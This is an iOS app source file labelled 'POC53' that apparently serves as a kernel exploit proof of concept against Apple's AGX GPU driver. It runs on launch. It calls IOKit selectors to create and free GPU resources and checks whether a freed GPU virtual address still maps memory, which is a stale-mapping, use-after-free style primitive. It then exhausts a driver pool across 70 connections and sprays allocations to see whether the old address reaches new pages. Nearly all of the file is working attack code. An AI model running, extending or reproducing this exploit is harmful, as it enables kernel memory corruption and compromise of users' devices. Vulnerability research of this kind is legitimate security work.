#import <UIKit/UIKit.h>
#import <Metal/Metal.h>
#import <IOKit/IOKitLib.h>
#import <objc/runtime.h>
#include <stdio.h>
#include <dlfcn.h>
#include <initializer_list>
#include <mach/mach_port.h>
#include <stdint.h>
#include <string.h>
#include <stdlib.h>
#include <unistd.h>
#include <pthread.h>
#include <mach/mach.h>
#include <dispatch/dispatch.h>
#include "/tmp/sptm_parallel/probe_oracle/stale_tlb_oracle.h"

typedef struct {
    io_connect_t conn;
    uint32_t sel;
    uint64_t sIn[8]; uint32_t sInCnt;
    uint8_t stIn[0x440]; size_t stInSz;
    uint64_t sOut[8]; uint32_t sOutCnt;
    uint8_t stOut[0x400]; size_t stOutSz;
    kern_return_t kr;
    dispatch_semaphore_t sem;
} CallJob;

static void *callWorker(void *p) {
    CallJob *j = (CallJob*)p;
    uint32_t sOutCnt = j->sOutCnt;
    size_t stOutSz = j->stOutSz;
    j->kr = IOConnectCallMethod(j->conn, j->sel,
                                j->sInCnt ? j->sIn : NULL, j->sInCnt,
                                j->stInSz ? j->stIn : NULL, j->stInSz,
                                sOutCnt ? j->sOut : NULL, &sOutCnt,
                                stOutSz ? j->stOut : NULL, &stOutSz);
    j->sOutCnt = sOutCnt; j->stOutSz = stOutSz;
    dispatch_semaphore_signal(j->sem);
    return NULL;
}

static int doCall(io_connect_t conn, uint32_t sel, const uint64_t *sIn, uint32_t sInCnt,
                  const void *stIn, size_t stInSz, uint32_t wantOutSz, CallJob *outRes, int timeoutMs) {
    CallJob *j = (CallJob*)calloc(1, sizeof(CallJob));
    j->conn = conn; j->sel = sel;
    if (sIn && sInCnt) memcpy(j->sIn, sIn, sInCnt * 8);
    j->sInCnt = sInCnt;
    if (stIn && stInSz) memcpy(j->stIn, stIn, stInSz > sizeof(j->stIn) ? sizeof(j->stIn) : stInSz);
    j->stInSz = stInSz;
    j->sOutCnt = (wantOutSz == 8) ? 1 : 0;
    j->stOutSz = (wantOutSz == 8) ? 0 : wantOutSz;
    j->sem = dispatch_semaphore_create(0);
    pthread_t th;
    if (pthread_create(&th, NULL, callWorker, j) != 0) { free(j); return -99; }
    pthread_detach(th);
    long w = dispatch_semaphore_wait(j->sem, dispatch_time(DISPATCH_TIME_NOW, (int64_t)timeoutMs * NSEC_PER_MSEC));
    if (w != 0) return -1;
    if (outRes) *outRes = *j;
    int kr = j->kr;
    free(j);
    return kr == 0 ? 0 : -2;
}

static NSString* kWarmSrc = @R"MSL(
#include <metal_stdlib>
using namespace metal;
kernel void warm_store(const device uint64_t* addrs [[buffer(0)]],
                       constant uint32_t& base [[buffer(1)]],
                       constant uint32_t& count [[buffer(2)]],
                       uint tid [[thread_position_in_grid]]) {
    if (tid >= count) return;
    device atomic_uint* p = (device atomic_uint*)(uintptr_t)addrs[tid];
    atomic_exchange_explicit(p, base + tid, memory_order_relaxed);
}
)MSL";

static id<MTLComputePipelineState> getPso(id<MTLDevice> dev) {
    NSError *err = nil;
    id<MTLLibrary> lib = [dev newLibraryWithSource:kWarmSrc options:nil error:&err];
    if (!lib) return nil;
    return [dev newComputePipelineStateWithFunction:[lib newFunctionWithName:@"warm_store"] error:&err];
}

static int gpuWriteToVA(id<MTLDevice> dev, id<MTLCommandQueue> q, id<MTLComputePipelineState> pso,
                        const uint64_t *vas, uint32_t count, uint32_t warmBase) {
    id<MTLBuffer> ab = [dev newBufferWithLength:4096 options:MTLResourceStorageModeShared];
    memcpy(ab.contents, vas, count * 8);
    id<MTLCommandBuffer> cb = [q commandBuffer];
    id<MTLComputeCommandEncoder> e = [cb computeCommandEncoder];
    [e setComputePipelineState:pso];
    [e setBuffer:ab offset:0 atIndex:0];
    [e setBytes:&warmBase length:4 atIndex:1];
    uint32_t n = count;
    [e setBytes:&n length:4 atIndex:2];
    [e dispatchThreads:MTLSizeMake(count,1,1) threadsPerThreadgroup:MTLSizeMake(count,1,1)];
    [e endEncoding];
    dispatch_semaphore_t sem = dispatch_semaphore_create(0);
    [cb addCompletedHandler:^(id<MTLCommandBuffer> b){ (void)b; dispatch_semaphore_signal(sem); }];
    [cb commit];
    if (dispatch_semaphore_wait(sem, dispatch_time(DISPATCH_TIME_NOW, 500*NSEC_PER_MSEC)) != 0) return 0;
    return cb.status == MTLCommandBufferStatusCompleted ? 1 : 0;
}

#include "/tmp/sptm_parallel/steal_gart/mtl_multi_gart.h"

static io_connect_t findMetalConn(id<MTLDevice> dev, id<MTLCommandQueue> q, id<MTLComputePipelineState> pso) {
    // Official proven path from session 53: MTLMG_CreateDevices(1) -> MTLMG_DeviceConnect(0)
    // ALSO try _deviceRef+0x14 directly on default dev for comparison (no blind pointer chase).
    void *p1[1] = {0};
    uint32_t made = MTLMG_CreateDevices(1, p1);
    io_connect_t cMtlmg = MTLMG_DeviceConnect(0);
    printf("[FIND] MTLMG made=%u conn0=0x%x\n", made, cMtlmg); fflush(stdout);

    // Find Metal default device's IOConnect via IORegistryEntryGetChildIterator or _deviceRef ivar (safe ivar lookup)
    io_connect_t cDefault = 0;
    for (Class cls = object_getClass(dev); cls; cls = class_getSuperclass(cls)) {
        Ivar iv = class_getInstanceVariable(cls, "_deviceRef");
        if (iv) {
            uintptr_t dref = *(uintptr_t*)((uint8_t*)(__bridge void*)dev + ivar_getOffset(iv));
            if (dref) cDefault = *(uint32_t*)(dref + 0x14);
            break;
        }
    }
    printf("[FIND] default dev _deviceRef conn=0x%x\n", cDefault); fflush(stdout);

    io_connect_t cands[2] = { cMtlmg, cDefault };
    for (int ci = 0; ci < 2; ci++) {
        io_connect_t p = cands[ci];
        if (!p) continue;
        uint8_t rIn[0x68]; memset(rIn, 0, sizeof(rIn));
        *(uint64_t*)(rIn + 0x48) = 0x10000;
        CallJob cj;
        int rc = doCall(p, 8, NULL, 0, rIn, 0x68, 0x200, &cj, 2000);
        if (rc != 0) { printf("[FIND] conn 0x%x sel8 rc=%d\n", p, rc); fflush(stdout); continue; }
        uint64_t va = *(uint64_t*)&cj.stOut[0x00];
        uint32_t rid = *(uint32_t*)&cj.stOut[0x24];
        uint64_t vas[4] = { va, va+16384, va+32768, va+49152 };
        uint32_t warmTag = 0x77000000u | ((p & 0xFFFF) << 4);
        gpuWriteToVA(dev, q, pso, vas, 4, warmTag);
        STO_ProbeResult pr = STO_ProbeExternalVA(vas, 4, warmTag, (__bridge void*)q, 300, 0);
        printf("[FIND] conn 0x%x va=%#llx rid=%u Metal-warm=%u zero=%u oth=%u\n", p, (unsigned long long)va, rid, pr.readWarmPages, pr.readZeroPages, pr.readOtherPages); fflush(stdout);
        uint64_t din[1] = { rid };
        CallJob dj;
        doCall(p, 9, din, 1, NULL, 0, 0, &dj, 2000);
        if (pr.readWarmPages == 4) return p;
    }
    return 0;
}

// Create A, warm, delete A via sel 9, then allocate B and spray new canary; check if A's old VA still reaches memory / B's pages.
static void runReleaseIdentityTrial(io_connect_t mconn, id<MTLDevice> dev, id<MTLCommandQueue> q, id<MTLComputePipelineState> pso, const char *tag) {
    printf("\n=== TRIAL [%s] on mconn=0x%x ===\n", tag, mconn); fflush(stdout);
    uint8_t rIn[0x68]; memset(rIn, 0, sizeof(rIn));
    *(uint64_t*)(rIn + 0x48) = 0x10000;
    CallJob ca;
    int rc = doCall(mconn, 8, NULL, 0, rIn, 0x68, 0x200, &ca, 2000);
    if (rc != 0) { printf("[%s] create A failed rc=%d\n", tag, rc); fflush(stdout); return; }
    uint64_t vaA = *(uint64_t*)&ca.stOut[0x00];
    uint32_t ridA = *(uint32_t*)&ca.stOut[0x24];
    uint64_t vasA[4] = { vaA, vaA+16384, vaA+32768, vaA+49152 };
    uint32_t warmA = 0xA0A00000u + (ridA << 8);
    gpuWriteToVA(dev, q, pso, vasA, 4, warmA);
    STO_ProbeResult pre = STO_ProbeExternalVA(vasA, 4, warmA, (__bridge void*)q, 300, 0);
    printf("[%s] A created rid=%u vaA=%#llx pre-del warm=%u/%u zero=%u oth=%u\n", tag, ridA, (unsigned long long)vaA, pre.readWarmPages, pre.totalPages, pre.readZeroPages, pre.readOtherPages); fflush(stdout);

    // Del A
    uint64_t din[1] = { ridA };
    CallJob dj;
    int rcd = doCall(mconn, 9, din, 1, NULL, 0, 0, &dj, 2000);
    printf("[%s] del A rc=%d\n", tag, rcd); fflush(stdout);

    for (int delayMs : {0, 5, 50}) {
        if (delayMs) usleep(delayMs * 1000);
        STO_ProbeResult post = STO_ProbeExternalVA(vasA, 4, warmA, (__bridge void*)q, 300, 0);
        printf("[%s] post-del(+%dms) OLD VA: comp=%d status=%d warm(A)=%u zero=%u oth=%u gwV=%u staleSuspected=%d\n",
               tag, delayMs, post.completed, (int)post.cbStatus, post.readWarmPages, post.readZeroPages, post.readOtherPages, post.guardWriteVerified, post.staleSuspected); fflush(stdout);
    }

    // Now allocate B0..B7 with distinct tags and see if OLD VA points to any B's physical pages
    uint32_t bTags[8];
    uint64_t bRids[8];
    for (int k = 0; k < 8; k++) {
        CallJob cb;
        doCall(mconn, 8, NULL, 0, rIn, 0x68, 0x200, &cb, 2000);
        uint64_t vaB = *(uint64_t*)&cb.stOut[0x00];
        bRids[k] = *(uint32_t*)&cb.stOut[0x24];
        uint64_t vb[4] = { vaB, vaB+16384, vaB+32768, vaB+49152 };
        bTags[k] = 0xB0000000u | (k << 16);
        gpuWriteToVA(dev, q, pso, vb, 4, bTags[k]);
    }
    // Probe old VA A reading raw values to inspect what values are there now
    uint64_t readVals[4] = {0,0,0,0};
    // Use STO_ProbeExternalVA with each candidate bTag and with warmA to see exact hit counts, plus guarded write verification
    STO_ProbeResult checkA = STO_ProbeExternalVA(vasA, 4, warmA, (__bridge void*)q, 300, 0);
    printf("[%s] AFTER B spray: OLD VA still warm(A)=%u gwV(A)=%u staleSuspected=%d\n", tag, checkA.readWarmPages, checkA.guardWriteVerified, checkA.staleSuspected); fflush(stdout);
    for (int k = 0; k < 8; k++) {
        STO_ProbeResult chkB = STO_ProbeExternalVA(vasA, 4, bTags[k], (__bridge void*)q, 300, 0);
        if (chkB.readWarmPages > 0) {
            printf("[%s] *** OLD VA A HITS B%d TAG! warm(B%d)=%u gwV=%u staleSuspected=%d (A va=%#llx ridB=%llu) ***\n",
                   tag, k, k, chkB.readWarmPages, chkB.guardWriteVerified, chkB.staleSuspected, (unsigned long long)vaA, (unsigned long long)bRids[k]); fflush(stdout);
        }
    }
    // Cleanup B
    for (int k = 0; k < 8; k++) {
        uint64_t bdel[1] = { bRids[k] };
        CallJob bdj;
        doCall(mconn, 9, bdel, 1, NULL, 0, 0, &bdj, 1000);
    }
}

static void runAll() {
    @autoreleasepool {
        setbuf(stdout, NULL);
        printf("=== POC53 BEGIN ===\n"); fflush(stdout);
        printf("iOS version: %s\n", UIDevice.currentDevice.systemVersion.UTF8String); fflush(stdout);
        id<MTLDevice> dev = MTLCreateSystemDefaultDevice();
        id<MTLCommandQueue> q = [dev newCommandQueue];
        id<MTLComputePipelineState> pso = getPso(dev);
        printf("dev=%p q=%p pso=%p\n", (__bridge void*)dev, (__bridge void*)q, (__bridge void*)pso); fflush(stdout);

        // Part 1: Baseline on Metal GART (no stealing)
        io_connect_t mconn = findMetalConn(dev, q, pso);
        if (mconn) {
            runReleaseIdentityTrial(mconn, dev, q, pso, "BASELINE-1");
            runReleaseIdentityTrial(mconn, dev, q, pso, "BASELINE-2");
        } else {
            printf("Could not identify Metal GART conn; trying direct IOServiceOpen type=1 conn anyway\n"); fflush(stdout);
        }

        // Part 2: Pool exhaustion + steal trigger via raw type=1 conns (sel 6 + sel 14 + sel 24 + sel 12 + sel 25)
        printf("\n=== STEAL TRIGGER PHASE ===\n"); fflush(stdout);
        io_service_t svc = IOServiceGetMatchingService(kIOMainPortDefault, IOServiceMatching("AGXAcceleratorG18P"));
        enum { NCONN = 70 };
        io_connect_t conns[NCONN]; memset(conns, 0, sizeof(conns));
        uint64_t qids[NCONN]; memset(qids, 0, sizeof(qids));
        int nOpen = 0;
        for (int i = 0; i < NCONN; i++) {
            io_connect_t c = 0;
            kern_return_t kr = IOServiceOpen(svc, mach_task_self(), 1, &c);
            if (kr != 0 || !c) continue;
            conns[nOpen] = c;
            uint8_t qIn[0x410]; memset(qIn, 0, sizeof(qIn));
            uint8_t qOut[16]; memset(qOut, 0, 16); size_t qOutSz = 16;
            CallJob cq;
            int rc = doCall(c, 6, NULL, 0, qIn, 0x410, 16, &cq, 2000);
            if (rc == 0) {
                qids[nOpen] = *(uint64_t*)cq.stOut;
                uint64_t nsIn[2] = { 0x100, 0x28 };
                CallJob nq;
                doCall(c, 14, nsIn, 2, NULL, 0, 16, &nq, 2000);
                uint64_t nqId = *(uint32_t*)&nq.stOut[8];
                uint64_t bIn[2] = { qids[nOpen], nqId };
                doCall(c, 24, bIn, 2, NULL, 0, 0, NULL, 2000);
            }
            nOpen++;
        }
        printf("Opened %d conns with queues (qid[0]=%llu)\n", nOpen, (unsigned long long)qids[0]); fflush(stdout);

        // Allocate segment shmem via sel 12 {1, 0x10000} and submit via sel 25
        int okSubmit = 0, st0 = 0;
        for (int i = 0; i < nOpen; i++) {
            io_connect_t c = conns[i];
            uint64_t s12in[2] = { 1, 0x10000 };
            CallJob r12;
            int r12rc = doCall(c, 12, s12in, 2, NULL, 0, 16, &r12, 2000);
            uint32_t id8 = *(uint32_t*)&r12.stOut[8];
            uint32_t id12 = *(uint32_t*)&r12.stOut[12];
            if (i < 3) printf("conn[%d] sel12 {1,0x10000}: rc=%d id8=%u id12=%u\n", i, r12rc, id8, id12);
            if (r12rc != 0) continue;
            // Also create a small resource via sel 8 and use its rid as alternative
            uint8_t rIn[0x68]; memset(rIn, 0, sizeof(rIn));
            *(uint64_t*)(rIn + 0x48) = 0x10000;
            CallJob cr8;
            doCall(c, 8, NULL, 0, rIn, 0x68, 0x200, &cr8, 1000);
            uint32_t rid8 = *(uint32_t*)&cr8.stOut[0x24];

            uint32_t cand[3] = { 1, id8, rid8 };
            int doneOne = 0;
            for (int ci = 0; ci < 3 && !doneOne; ci++) {
                uint32_t v = cand[ci];
                if (!v) continue;
                uint8_t rec[0x40]; memset(rec, 0, sizeof(rec));
                *(uint32_t*)(rec+0) = v; *(uint32_t*)(rec+4) = v;
                uint64_t si25[4] = { qids[i], 0, 1, 0x40 };
                CallJob s25;
                int rcs = doCall(c, 25, si25, 4, rec, 0x40, 8, &s25, 1500);
                uint64_t status = s25.sOut[0];
                if (i < 3 || status == 0) {
                    printf("conn[%d] submit v=%u rc=%d kr=%#x status=%llu\n", i, v, rcs, (unsigned)s25.kr, (unsigned long long)status);
                }
                if (rcs == 0) okSubmit++;
                if (rcs == 0 && status == 0) { st0++; doneOne = 1; }
            }
            usleep(5000);
        }
        printf("Submit ok(kr=0) = %d, status=0 count = %d / %d\n", okSubmit, st0, nOpen); fflush(stdout);
        usleep(200000);

        // Re-test on Metal GART after pool churn / stealing
        if (mconn) {
            runReleaseIdentityTrial(mconn, dev, q, pso, "POST-STEAL-1");
            runReleaseIdentityTrial(mconn, dev, q, pso, "POST-STEAL-2");
        }

        // Keep conns alive while probing finishes, then leave without closing abruptly to avoid panic on invalid contexts
        printf("=== POC53 DONE ===\n"); fflush(stdout);
        usleep(500*1000);
        exit(0);
    }
}

@interface AppDelegate : UIResponder <UIApplicationDelegate>
@end
@implementation AppDelegate
- (BOOL)application:(UIApplication *)application didFinishLaunchingWithOptions:(NSDictionary *)opts {
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{ runAll(); });
    return YES;
}
- (UISceneConfiguration *)application:(UIApplication *)application configurationForConnectingSceneSession:(UISceneSession *)session options:(UISceneConnectionOptions *)options {
    return [[UISceneConfiguration alloc] initWithName:@"Default" sessionRole:session.role];
}
@end

int main(int argc, char **argv) { @autoreleasepool { return UIApplicationMain(argc, argv, nil, NSStringFromClass(AppDelegate.class)); } }
